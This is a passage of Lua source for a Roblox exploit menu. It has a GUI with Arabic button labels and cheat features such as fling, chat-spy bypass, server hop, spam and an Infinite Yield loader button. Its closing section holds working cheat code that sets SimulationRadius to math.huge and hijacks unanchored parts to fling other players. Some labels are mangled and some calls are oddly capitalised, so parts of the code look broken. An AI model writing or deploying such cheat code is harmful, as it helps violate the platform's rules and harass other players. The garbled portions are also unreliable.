    getgenv().B3b3AnimationButtonR15.Name = "B3b3AnimationR15"
    getgenv().B3b3AnimationButtonR15.Parent = DancingSectionFrame
    getgenv().B3b3AnimationButtonR15.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    getgenv().B3b3AnimationButtonR15.BackgroundTransparency = 0.5
    getgenv().B3b3AnimationButtonR15.BorderColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().B3b3AnimationButtonR15.BorderSizePixel = 0
    getgenv().B3b3AnimationButtonR15.Position = UDim2.new(0, 25, 0, 275)
    getgenv().B3b3AnimationButtonR15.Size = UDim2.new(0, 150, 0, 30)
    getgenv().B3b3AnimationButtonR15.Font = Enum.Font.Oswald
    getgenv().B3b3AnimationButtonR15.Text = "\239\191\189\216\185\216\168\216\185 (R15)"
    getgenv().B3b3AnimationButtonR15.TextColor3 = Color3.fromRGB(0, 0, 0)
    getgenv().B3b3AnimationButtonR15.TextScaled = true
    getgenv().B3b3AnimationButtonR15.TextSize = 14
    getgenv().B3b3AnimationButtonR15.TextWrapped = true
    ChoseAnimationButton1.Name = "Chose_Animation_Button1"
    ChoseAnimationButton1.Parent = AnimationsSection
    ChoseAnimationButton1.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    ChoseAnimationButton1.BackgroundTransparency = 0.5
    ChoseAnimationButton1.BorderColor3 = Color3.fromRGB(0, 0, 0)
    ChoseAnimationButton1.BorderSizePixel = 0
    ChoseAnimationButton1.Position = UDim2.new(0, 25, 0, 100)
    ChoseAnimationButton1.Size = UDim2.new(0, 150, 0, 60)
    ChoseAnimationButton1.Font = Enum.Font.Oswald
    ChoseAnimationButton1.Text = "\239\191\189\217\134\217\133\217\138\216\180\217\134 \216\173\216\177\217\131\216\167\216\170\n" .. utf8.char(128378, 127995)
    ChoseAnimationButton1.TextColor3 = Color3.fromRGB(0, 0, 0)
    ChoseAnimationButton1.TextScaled = true
    ChoseAnimationButton1.TextSize = 14
    ChoseAnimationButton1.TextWrapped = true
    AnimationButton2.Name = "Chose_Animation_Button2"
    AnimationButton2.Parent = AnimationsSection
    AnimationButton2.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    AnimationButton2.BackgroundTransparency = 0.5
    AnimationButton2.BorderColor3 = Color3.fromRGB(0, 0, 0)
    AnimationButton2.BorderSizePixel = 0
    AnimationButton2.Position = UDim2.new(0, 210, 0, 100)
    AnimationButton2.Size = UDim2.new(0, 150, 0, 60)
    AnimationButton2.Font = Enum.Font.Oswald
    AnimationButton2.Text = "\239\191\189\217\134\217\133\217\138\216\180\217\134 \217\133\217\138\216\180\216\167\216\170\n" .. utf8.char(128694, 127995) .. utf8.char(8205) .. utf8.char(9794, 65039)
    AnimationButton2.TextColor3 = Color3.fromRGB(0, 0, 0)
    AnimationButton2.TextScaled = true
    AnimationButton2.TextSize = 14
    AnimationButton2.TextWrapped = true
    MiscSectionFrame.Name = "Misc_Section"
    MiscSectionFrame.Parent = BackgroundImageLabel
    MiscSectionFrame.Active = true
    MiscSectionFrame.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    MiscSectionFrame.BackgroundTransparency = 1
    MiscSectionFrame.BorderColor3 = Color3.fromRGB(0, 0, 0)
    MiscSectionFrame.BorderSizePixel = 0
    MiscSectionFrame.Position = UDim2.new(0, 105, 0, 30)
    MiscSectionFrame.Size = UDim2.new(0, 395, 0, 320)
    MiscSectionFrame.Visible = false
    MiscSectionFrame.CanvasSize = UDim2.new(0, 0, 1.05, 0)
    MiscSectionFrame.ScrollBarThickness = 5
    AntiFlingButton.Name = "AntiFling_Button"
    AntiFlingButton.Parent = MiscSectionFrame
    AntiFlingButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    AntiFlingButton.BackgroundTransparency = 0.5
    AntiFlingButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    AntiFlingButton.BorderSizePixel = 0
    AntiFlingButton.Position = UDim2.new(0, 25, 0, 25)
    AntiFlingButton.Size = UDim2.new(0, 150, 0, 30)
    AntiFlingButton.Font = Enum.Font.Oswald
    AntiFlingButton.Text = "\239\191\189\216\182\216\167\216\175 \217\129\217\132\217\134\217\130"
    AntiFlingButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    AntiFlingButton.TextScaled = true
    AntiFlingButton.TextSize = 14
    AntiFlingButton.TextWrapped = true
    AntiAFKButton.Name = "AntiAFK_Button"
    AntiAFKButton.Parent = MiscSectionFrame
    AntiAFKButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    AntiAFKButton.BackgroundTransparency = 0.5
    AntiAFKButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    AntiAFKButton.BorderSizePixel = 0
    AntiAFKButton.Position = UDim2.new(0, 25, 0, 75)
    AntiAFKButton.Size = UDim2.new(0, 150, 0, 30)
    AntiAFKButton.Font = Enum.Font.Oswald
    AntiAFKButton.Text = "\239\191\189\216\182\216\167\216\175 \216\167\217\129\217\131"
    AntiAFKButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    AntiAFKButton.TextScaled = true
    AntiAFKButton.TextSize = 14
    AntiAFKButton.TextWrapped = true
    AntiChatSpyButton.Name = "AntiChatSpy_Button"
    AntiChatSpyButton.Parent = MiscSectionFrame
    AntiChatSpyButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    AntiChatSpyButton.BackgroundTransparency = 0.5
    AntiChatSpyButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    AntiChatSpyButton.BorderSizePixel = 0
    AntiChatSpyButton.Position = UDim2.new(0, 210, 0, 25)
    AntiChatSpyButton.Size = UDim2.new(0, 150, 0, 30)
    AntiChatSpyButton.Font = Enum.Font.Oswald
    AntiChatSpyButton.Text = "\239\191\189\216\182\216\167\216\175 \216\167\216\186\216\170\216\181\216\167\216\168"
    AntiChatSpyButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    AntiChatSpyButton.TextScaled = true
    AntiChatSpyButton.TextSize = 14
    AntiChatSpyButton.TextWrapped = true
    ShadersButton.Name = "Shaders_Button"
    ShadersButton.Parent = MiscSectionFrame
    ShadersButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    ShadersButton.BackgroundTransparency = 0.5
    ShadersButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    ShadersButton.BorderSizePixel = 0
    ShadersButton.Position = UDim2.new(0, 210, 0, 75)
    ShadersButton.Size = UDim2.new(0, 150, 0, 30)
    ShadersButton.Font = Enum.Font.Oswald
    ShadersButton.Text = "\239\191\189\216\167\216\175\216\177 "
    ShadersButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    ShadersButton.TextScaled = true
    ShadersButton.TextSize = 14
    ShadersButton.TextWrapped = true
    DayButton.Name = "Day_Button"
    DayButton.Parent = MiscSectionFrame
    DayButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    DayButton.BackgroundTransparency = 0.5
    DayButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    DayButton.BorderSizePixel = 0
    DayButton.Position = UDim2.new(0, 25, 0, 125)
    DayButton.Size = UDim2.new(0, 150, 0, 30)
    DayButton.Font = Enum.Font.Oswald
    DayButton.Text = "\239\191\189\216\168\216\167\216\173"
    DayButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    DayButton.TextScaled = true
    DayButton.TextSize = 14
    DayButton.TextWrapped = true
    NightButton.Name = "Night_Button"
    NightButton.Parent = MiscSectionFrame
    NightButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    NightButton.BackgroundTransparency = 0.5
    NightButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    NightButton.BorderSizePixel = 0
    NightButton.Position = UDim2.new(0, 210, 0, 125)
    NightButton.Size = UDim2.new(0, 150, 0, 30)
    NightButton.Font = Enum.Font.Oswald
    NightButton.Text = "\239\191\189\217\138\217\132"
    NightButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    NightButton.TextScaled = true
    NightButton.TextSize = 14
    NightButton.TextWrapped = true
    RejoinButton.Name = "Rejoin_Button"
    RejoinButton.Parent = MiscSectionFrame
    RejoinButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    RejoinButton.BackgroundTransparency = 0.5
    RejoinButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    RejoinButton.BorderSizePixel = 0
    RejoinButton.Position = UDim2.new(0, 25, 0, 225)
    RejoinButton.Size = UDim2.new(0, 150, 0, 30)
    RejoinButton.Font = Enum.Font.Oswald
    RejoinButton.Text = "\239\191\189\216\185\216\167\216\175\216\169 \216\167\217\132\216\167\217\134\216\182\217\133\216\167\217\133"
    RejoinButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    RejoinButton.TextScaled = true
    RejoinButton.TextSize = 14
    RejoinButton.TextWrapped = true
    InfYieldButton.Name = "InfYield_Button"
    InfYieldButton.Parent = MiscSectionFrame
    InfYieldButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    InfYieldButton.BackgroundTransparency = 0.5
    InfYieldButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    InfYieldButton.BorderSizePixel = 0
    InfYieldButton.Position = UDim2.new(0, 25, 0, 175)
    InfYieldButton.Size = UDim2.new(0, 150, 0, 30)
    InfYieldButton.Font = Enum.Font.Oswald
    InfYieldButton.Text = "\239\191\189\216\175\217\133\217\134 IY"
    InfYieldButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    InfYieldButton.TextScaled = true
    InfYieldButton.TextSize = 14
    InfYieldButton.TextWrapped = true
    FreeEmotesButton.Name = "FreeEmotes_Button"
    FreeEmotesButton.Parent = MiscSectionFrame
    FreeEmotesButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    FreeEmotesButton.BackgroundTransparency = 0.5
    FreeEmotesButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    FreeEmotesButton.BorderSizePixel = 0
    FreeEmotesButton.Position = UDim2.new(0, 210, 0, 175)
    FreeEmotesButton.Size = UDim2.new(0, 150, 0, 30)
    FreeEmotesButton.Font = Enum.Font.Oswald
    FreeEmotesButton.Text = "\239\191\189\217\130\216\181\216\167\216\170 \217\133\216\172\216\167\217\134\217\138\216\169"
    FreeEmotesButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    FreeEmotesButton.TextScaled = true
    FreeEmotesButton.TextSize = 14
    FreeEmotesButton.TextWrapped = true
    ServerHopButton.Name = "Serverhop_Button"
    ServerHopButton.Parent = MiscSectionFrame
    ServerHopButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    ServerHopButton.BackgroundTransparency = 0.5
    ServerHopButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    ServerHopButton.BorderSizePixel = 0
    ServerHopButton.Position = UDim2.new(0, 210, 0, 225)
    ServerHopButton.Size = UDim2.new(0, 150, 0, 30)
    ServerHopButton.Font = Enum.Font.Oswald
    ServerHopButton.Text = "\239\191\189\216\186\217\138\217\138\216\177 \216\167\217\132\216\179\217\138\216\177\217\129\216\177"
    ServerHopButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    ServerHopButton.TextScaled = true
    ServerHopButton.TextSize = 14
    ServerHopButton.TextWrapped = true
    AdButton.Name = "Ad_Button"
    AdButton.Parent = MiscSectionFrame
    AdButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    AdButton.BackgroundTransparency = 0.5
    AdButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    AdButton.BorderSizePixel = 0
    AdButton.Position = UDim2.new(0, 25, 0, 263)
    AdButton.Size = UDim2.new(0, 335, 0, 30)
    AdButton.Font = Enum.Font.Oswald
    AdButton.Text = "\239\191\189\217\131\216\177\216\168\216\170\216\167\216\170 \216\167\216\174\216\177\217\137"
    AdButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    AdButton.TextScaled = true
    AdButton.TextSize = 14
    AdButton.TextWrapped = true
    ChatBoxInput.Name = "ChatBox_Input"
    ChatBoxInput.Parent = MiscSectionFrame
    ChatBoxInput.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    ChatBoxInput.BorderColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    ChatBoxInput.Position = UDim2.new(0, 25, 0, 298)
    ChatBoxInput.Size = UDim2.new(0, 335, 0, 60)
    ChatBoxInput.Font = Enum.Font.Oswald
    ChatBoxInput.PlaceholderText = "\239\191\189\216\174\216\170\216\177\216\167\217\130 \216\167\217\132\216\180\216\167\216\170 [\217\133\216\167\216\185\217\132\217\138\217\135\216\167 \216\168\216\167\217\134\216\175 \216\185\217\132\217\137 \216\182\217\133\216\167\217\134\216\170\217\138] .                                                                         "
    ChatBoxInput.Text = ""
    ChatBoxInput.TextColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    ChatBoxInput.TextSize = 14
    ChatBoxInput.TextWrapped = true
    ChatBoxInput.TextXAlignment = Enum.TextXAlignment.Left
    ChatBoxInput.TextYAlignment = Enum.TextYAlignment.Top
    CreditsScrollingFrame.Name = "Credits_Section"
    CreditsScrollingFrame.Parent = BackgroundImageLabel
    CreditsScrollingFrame.Active = true
    CreditsScrollingFrame.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    CreditsScrollingFrame.BackgroundTransparency = 1
    CreditsScrollingFrame.BorderColor3 = Color3.fromRGB(0, 0, 0)
    CreditsScrollingFrame.BorderSizePixel = 0
    CreditsScrollingFrame.Position = UDim2.new(0, 105, 0, 30)
    CreditsScrollingFrame.Size = UDim2.new(0, 395, 0, 320)
    CreditsScrollingFrame.Visible = false
    CreditsScrollingFrame.CanvasSize = UDim2.new(0, 0, 0.8, 0)
    CreditsScrollingFrame.ScrollBarThickness = 5
    CreditsLabel.Name = "Credits_Label"
    CreditsLabel.Parent = CreditsScrollingFrame
    CreditsLabel.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    CreditsLabel.BorderColor3 = Color3.fromRGB(0, 0, 0)
    CreditsLabel.BorderSizePixel = 0
    CreditsLabel.Position = UDim2.new(0, 25, 0, 150)
    CreditsLabel.Size = UDim2.new(0, 350, 0, 150)
    CreditsLabel.Font = Enum.Font.SourceSans
    CreditsLabel.Text = "Made By : @i.vr7, @7sone \nDiscord: discord.gg/vr7\nLast Update: 2025/7/16\nVersion: " .. "v" .. VersionNumber
    CreditsLabel.TextColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    CreditsLabel.TextSize = 24
    CreditsLabel.TextWrapped = true
    CreditsLabel.TextXAlignment = Enum.TextXAlignment.Left
    CreditsLabel.TextYAlignment = Enum.TextYAlignment.Top
    WhoWeAreButton.Name = "WhoWeAre_Button"
    WhoWeAreButton.Parent = CreditsScrollingFrame
    WhoWeAreButton.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    WhoWeAreButton.BackgroundTransparency = 0.5
    WhoWeAreButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    WhoWeAreButton.BorderSizePixel = 0
    WhoWeAreButton.Position = UDim2.new(0, 40, 0, 255)
    WhoWeAreButton.Size = UDim2.new(0, 300, 0, 30)
    WhoWeAreButton.Font = Enum.Font.Oswald
    WhoWeAreButton.Text = "\239\191\189\217\134 \217\134\216\173\217\134\216\159"
    WhoWeAreButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    WhoWeAreButton.TextScaled = true
    WhoWeAreButton.TextSize = 14
    WhoWeAreButton.TextWrapped = true
    TrollFaceImage.Name = "TrollFace"
    TrollFaceImage.Parent = BackgroundImageLabel
    TrollFaceImage.AnchorPoint = Vector2.new(0.5, 0.44)
    TrollFaceImage.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    TrollFaceImage.BackgroundTransparency = 1
    TrollFaceImage.BorderColor3 = Color3.fromRGB(0, 0, 0)
    TrollFaceImage.BorderSizePixel = 0
    TrollFaceImage.Rotation = - 25
    TrollFaceImage.ScaleType = Enum.ScaleType.Fit
    TrollFaceImage.Size = UDim2.new(0, 121, 0, 102)
    TrollFaceImage.Image = "rbxassetid://8776783827"
    TrollFaceImage.ImageColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    ServerImageLabel.Name = "Server Image"
    ServerImageLabel.Parent = CreditsScrollingFrame
    ServerImageLabel.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    ServerImageLabel.BackgroundTransparency = 1
    ServerImageLabel.BorderColor3 = Color3.fromRGB(0, 0, 0)
    ServerImageLabel.BorderSizePixel = 0
    ServerImageLabel.Size = UDim2.new(0, 350, 0, 130)
    ServerImageLabel.Position = UDim2.new(0, 25, 0, 10)
    ServerImageLabel.Image = "rbxassetid://136772242182146"
    ServerImageLabel.ImageColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    local AssetsTrailClone = UIStrokeInstance:Clone()
    AssetsTrailClone.Color = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    AssetsTrailClone.Parent = ServerImageLabel
    AssetsFolder.Name = "Assets"
    AssetsFolder.Parent = MainScreenGui
    TicketAssetButton.Name = "Ticket_Asset"
    TicketAssetButton.Parent = AssetsFolder
    TicketAssetButton.AnchorPoint = Vector2.new(0, 0.5)
    TicketAssetButton.BackgroundTransparency = 1
    TicketAssetButton.BorderSizePixel = 0
    TicketAssetButton.LayoutOrder = 5
    TicketAssetButton.Position = UDim2.new(1, 5, 0.5, 0)
    TicketAssetButton.Size = UDim2.new(0, 25, 0, 25)
    TicketAssetButton.ZIndex = 2
    TicketAssetButton.Image = "rbxassetid://3926305904"
    TicketAssetButton.ImageColor3 = Color3.fromRGB(255, 0, 0)
    TicketAssetButton.ImageRectOffset = Vector2.new(424, 4)
    TicketAssetButton.ImageRectSize = Vector2.new(36, 36)
    ClickAssetButton.Name = "Click_Asset"
    ClickAssetButton.Parent = AssetsFolder
    ClickAssetButton.AnchorPoint = Vector2.new(0, 0.5)
    ClickAssetButton.BackgroundTransparency = 1
    ClickAssetButton.BorderSizePixel = 0
    ClickAssetButton.Position = UDim2.new(1, 5, 0.5, 0)
    ClickAssetButton.Size = UDim2.new(0, 25, 0, 25)
    ClickAssetButton.ZIndex = 2
    ClickAssetButton.Image = "rbxassetid://3926305904"
    ClickAssetButton.ImageColor3 = Color3.fromRGB(100, 100, 100)
    ClickAssetButton.ImageRectOffset = Vector2.new(204, 964)
    ClickAssetButton.ImageRectSize = Vector2.new(36, 36)
    AngularVelocityEffect.AngularVelocity = Vector3.new(0, 0, 0)
    AngularVelocityEffect.MaxTorque = Vector3.new(50000, 50000, 50000)
    AngularVelocityEffect.GyroProportionalGain = 1250
    AngularVelocityEffect.Name = "BreakVelocity"
    AngularVelocityEffect.Parent = AssetsFolder
    FlyPadButton.Name = "Fly_Pad"
    FlyPadButton.Parent = AssetsFolder
    FlyPadButton.BackgroundTransparency = 1
    FlyPadButton.Position = UDim2.new(0.1, 0, 0.6, 0)
    FlyPadButton.Size = UDim2.new(0, 100, 0, 100)
    FlyPadButton.ZIndex = 2
    FlyPadButton.Image = "rbxassetid://6764432293"
    FlyPadButton.ImageRectOffset = Vector2.new(713, 315)
    FlyPadButton.ImageRectSize = Vector2.new(75, 75)
    FlyPadButton.Visible = false
    FlyPadGradient.Color = ColorSequence.new({
        ColorSequenceKeypoint.new(0, Color3.fromRGB(30, 30, 30)),
        ColorSequenceKeypoint.new(1, Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent))
    })
    FlyPadGradient.Rotation = 45
    FlyPadGradient.Parent = FlyPadButton
    FlyAButton.Name = "FlyAButton"
    FlyAButton.Parent = FlyPadButton
    FlyAButton.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    FlyAButton.BackgroundTransparency = 1
    FlyAButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    FlyAButton.BorderSizePixel = 0
    FlyAButton.Position = UDim2.new(0, 0, 0, 30)
    FlyAButton.Size = UDim2.new(0, 30, 0, 40)
    FlyAButton.Font = Enum.Font.Oswald
    FlyAButton.Text = ""
    FlyAButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    FlyAButton.TextSize = 25
    FlyAButton.TextWrapped = true
    FlyDButton.Name = "FlyDButton"
    FlyDButton.Parent = FlyPadButton
    FlyDButton.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    FlyDButton.BackgroundTransparency = 1
    FlyDButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    FlyDButton.BorderSizePixel = 0
    FlyDButton.Position = UDim2.new(0, 70, 0, 30)
    FlyDButton.Size = UDim2.new(0, 30, 0, 40)
    FlyDButton.Font = Enum.Font.Oswald
    FlyDButton.Text = ""
    FlyDButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    FlyDButton.TextSize = 25
    FlyDButton.TextWrapped = true
    FlyWButton.Name = "FlyWButton"
    FlyWButton.Parent = FlyPadButton
    FlyWButton.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    FlyWButton.BackgroundTransparency = 1
    FlyWButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    FlyWButton.BorderSizePixel = 0
    FlyWButton.Position = UDim2.new(0, 30, 0, 0)
    FlyWButton.Size = UDim2.new(0, 40, 0, 30)
    FlyWButton.Font = Enum.Font.Oswald
    FlyWButton.Text = ""
    FlyWButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    FlyWButton.TextSize = 25
    FlyWButton.TextWrapped = true
    FlySButton.Name = "FlySButton"
    FlySButton.Parent = FlyPadButton
    FlySButton.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    FlySButton.BackgroundTransparency = 1
    FlySButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    FlySButton.BorderSizePixel = 0
    FlySButton.Position = UDim2.new(0, 30, 0, 70)
    FlySButton.Size = UDim2.new(0, 40, 0, 30)
    FlySButton.Font = Enum.Font.Oswald
    FlySButton.Text = ""
    FlySButton.TextColor3 = Color3.fromRGB(0, 0, 0)
    FlySButton.TextSize = 25
    FlySButton.TextWrapped = true
    OpenCloseButton.Name = "OpenClose"
    OpenCloseButton.Parent = MainScreenGui
    OpenCloseButton.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
    OpenCloseButton.BorderColor3 = Color3.fromRGB(0, 0, 0)
    OpenCloseButton.BorderSizePixel = 0
    OpenCloseButton.Position = UDim2.new(0, 0, 0.5, 0)
    OpenCloseButton.Size = UDim2.new(0, 30, 0, 30)
    OpenCloseButton.ScaleType = Enum.ScaleType.Fit
    OpenCloseButton.Image = "rbxassetid://8776783827"
    OpenCloseButton.ImageColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
    UICornerInstance.CornerRadius = UDim.new(1, 0)
    UICornerInstance.Parent = OpenCloseButton
    function CreateRainbowTextLabel(ParentFrame, TextContent, LabelPosition, LabelRotation)
        local RainbowTextLabel = Instance.new("TextLabel", ParentFrame)
        RainbowTextLabel.Text = TextContent
        RainbowTextLabel.Size = UDim2.new(0, 60, 0, 30)
        RainbowTextLabel.Position = LabelPosition
        RainbowTextLabel.TextColor3 = Color3.fromRGB(85, 255, 127)
        RainbowTextLabel.TextScaled = true
        RainbowTextLabel.Font = Enum.Font.SourceSans
        RainbowTextLabel.TextSize = 20
        RainbowTextLabel.TextTransparency = 0
        RainbowTextLabel.BackgroundTransparency = 1
        RainbowTextLabel.TextStrokeTransparency = 0.8
        RainbowTextLabel.TextStrokeColor3 = Color3.fromRGB(0, 0, 0)
        RainbowTextLabel.Rotation = LabelRotation
        return RainbowTextLabel
    end
    function CreateButtonWithText(ParentFrame, ButtonName, ButtonText, ButtonPosition, ButtonText, TextColor)
        local ButtonInstance = Instance.new("TextButton", ParentFrame)
        ButtonInstance.Name = ButtonName
        ButtonInstance.BackgroundColor3 = Color3.fromRGB(PrimaryColorR, GreenComponent, BlueComponent)
        ButtonInstance.BackgroundTransparency = 0.5
        ButtonInstance.BorderColor3 = Color3.fromRGB(0, 0, 0)
        ButtonInstance.BorderSizePixel = 0
        ButtonInstance.Position = ButtonPosition
        ButtonInstance.Size = UDim2.new(0, 150, 0, 30)
        ButtonInstance.Font = Enum.Font.Oswald
        ButtonInstance.Text = ButtonText
        ButtonInstance.TextColor3 = Color3.fromRGB(0, 0, 0)
        ButtonInstance.TextScaled = true
        ButtonInstance.TextSize = 14
        ButtonInstance.TextWrapped = true
        if ButtonName == "VehicleFling_Button" or (ButtonName == "Ball_Fling" or (ButtonName == "Spam_Skins" or ButtonName == "Spamming_Commands")) then
            CreateToggle(ButtonInstance)
        else
            CreateClicker(ButtonInstance)
        end
        return {
            RainbowTextLabel = CreateRainbowTextLabel(ParentFrame, ButtonText, UDim2.new(0, ButtonPosition.X.Offset - 15, 0, ButtonPosition.Y.Offset + 15), TextColor),
            ToggleButton = ButtonInstance
        }
    end
    if game.PlaceId == 14201103742 or (game.PlaceId == 12123568130 or (game.PlaceId == 18209796679 or game.PlaceId == 17723040340)) then
        pcall(function()
            local Workspace = Game:GetService("Workspace")
            local RunService = Game:GetService("RunService")
            local LocalPlayer = Game.Players.LocalPlayer
            local HumanoidRootPart = (LocalPlayer.Character or LocalPlayer.CharacterAdded:Wait()):WaitForChild("HumanoidRootPart")
            local FlingFolder = Instance.new("Folder", Workspace)
            local FlingPart = Instance.new("Part", FlingFolder)
            local FlingAttachment = Instance.new("Attachment", FlingPart)
            FlingPart.Anchored = true
            FlingPart.CanCollide = false
            FlingPart.Transparency = 1
            if not getgenv().Network then
                getgenv().Network = {
                    BaseParts = {},
                    Velocity = Vector3.new(14.46262424, 14.46262424, 14.46262424)
                }
                function Network.RetainPart(RetainedPart)
                    if Typeof(RetainedPart) == "Instance" and (RetainedPart:IsA("BasePart") and (RetainedPart:IsDescendantOf(Workspace) and not RetainedPart:IsDescendantOf(Game.Players.LocalPlayer.Character))) then
                        table.insert(Network.BaseParts, RetainedPart)
                        RetainedPart.CustomPhysicalProperties = PhysicalProperties.New(0, 0, 0, 0, 0)
                        RetainedPart.CanCollide = false
                    end
                end;
                (function()
                    LocalPlayer.ReplicationFocus = Workspace
                    RunService.Heartbeat:Connect(function()
                        pcall(function()
                            Sethiddenproperty(LocalPlayer, "SimulationRadius", math.huge)
                            local BasePartsIterator, BasePartsTable, CurrentBasePart = pairs(Network.BaseParts)
                            while true do
                                local BasePartInstance
                                CurrentBasePart, BasePartInstance = BasePartsIterator(BasePartsTable, CurrentBasePart)
                                if CurrentBasePart == nil then
                                    break
                                end
                                if BasePartInstance:IsDescendantOf(Workspace) then
                                    BasePartInstance.Velocity = Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame.LookVector * 50
                                end
                            end
                        end)
                    end)
                end)()
            end
            function Flinger(TargetPart)
                if getgenv().Loopfling and (TargetPart:IsA("BasePart") and not TargetPart.Anchored) and (not TargetPart.Parent:FindFirstChild("Humanoid") and (not TargetPart.Parent:FindFirstChild("Head") and TargetPart.Name ~= "Handle")) then
                    local OriginalCFrame = Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame
                    Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame = CFrame.new(TargetPart.Position)
                    wait(0.7)
                    local NextFunction = next
                    local ChildObjects, CurrentChild = TargetPart:GetChildren()
                    while true do
                        local ChildInstance
                        CurrentChild, ChildInstance = NextFunction(ChildObjects, CurrentChild)
                        if CurrentChild == nil then
                            break
                        end
                        if ChildInstance:IsA("BodyAngularVelocity") or (ChildInstance:IsA("BodyForce") or (ChildInstance:IsA("BodyGyro") or (ChildInstance:IsA("BodyPosition") or (ChildInstance:IsA("BodyThrust") or (ChildInstance:IsA("BodyVelocity") or ChildInstance:IsA("RocketPropulsion")))))) then
                            ChildInstance:Destroy()
                        end
                    end
                    if TargetPart:FindFirstChild("Attachment") then
                        TargetPart:FindFirstChild("Attachment"):Destroy()
                    end
                    if TargetPart:FindFirstChild("AlignPosition") then
                        TargetPart:FindFirstChild("AlignPosition"):Destroy()
                    end
                    if TargetPart:FindFirstChild("Torque") then
                        TargetPart:FindFirstChild("Torque"):Destroy()
                    end
                    TargetPart.CustomPhysicalProperties = PhysicalProperties.New(0, 0, 0, 0, 0)
                    TargetPart.CanCollide = false
                    TargetPart.CanTouch = false
                    local AntiFlingTorque = Instance.new("Torque", TargetPart)
                    AntiFlingTorque.Torque = Vector3.new(100000, 100000, 100000)
                    local AlignPositionInstance = Instance.new("AlignPosition", TargetPart)
                    local AttachmentInstance = Instance.new("Attachment", TargetPart)
                    AntiFlingTorque.Attachment0 = AttachmentInstance
                    AlignPositionInstance.MaxForce = 1e17
                    AlignPositionInstance.MaxVelocity = math.huge
                    AlignPositionInstance.Responsiveness = 200
                    AlignPositionInstance.Attachment0 = AttachmentInstance
                    AlignPositionInstance.Attachment1 = FlingAttachment
                    Spawn(function()
                        while true do
                            task.wait()
                            if getgenv().Loopfling then
                                pcall(function()
                                    if Game.Players.LocalPlayer.Character.Humanoid.Health ~= 0 then
                                        getgenv().Look = Game.Players.LocalPlayer.Character.HumanoidRootPart.CFrame + Vector3.new(0, - 1, 0)
                                    end
                                end)
                            end
                            if getgenv().Ejnfja then
                                return
                            end
                        end
                    end)
                    Spawn(function()
                        TargetPart.CFrame = HumanoidRootPart.CFrame
                        if getgenv().Working then
                            return
                        else
                            local RotationAngle = 0
                            while true do
                                getgenv().Working = true
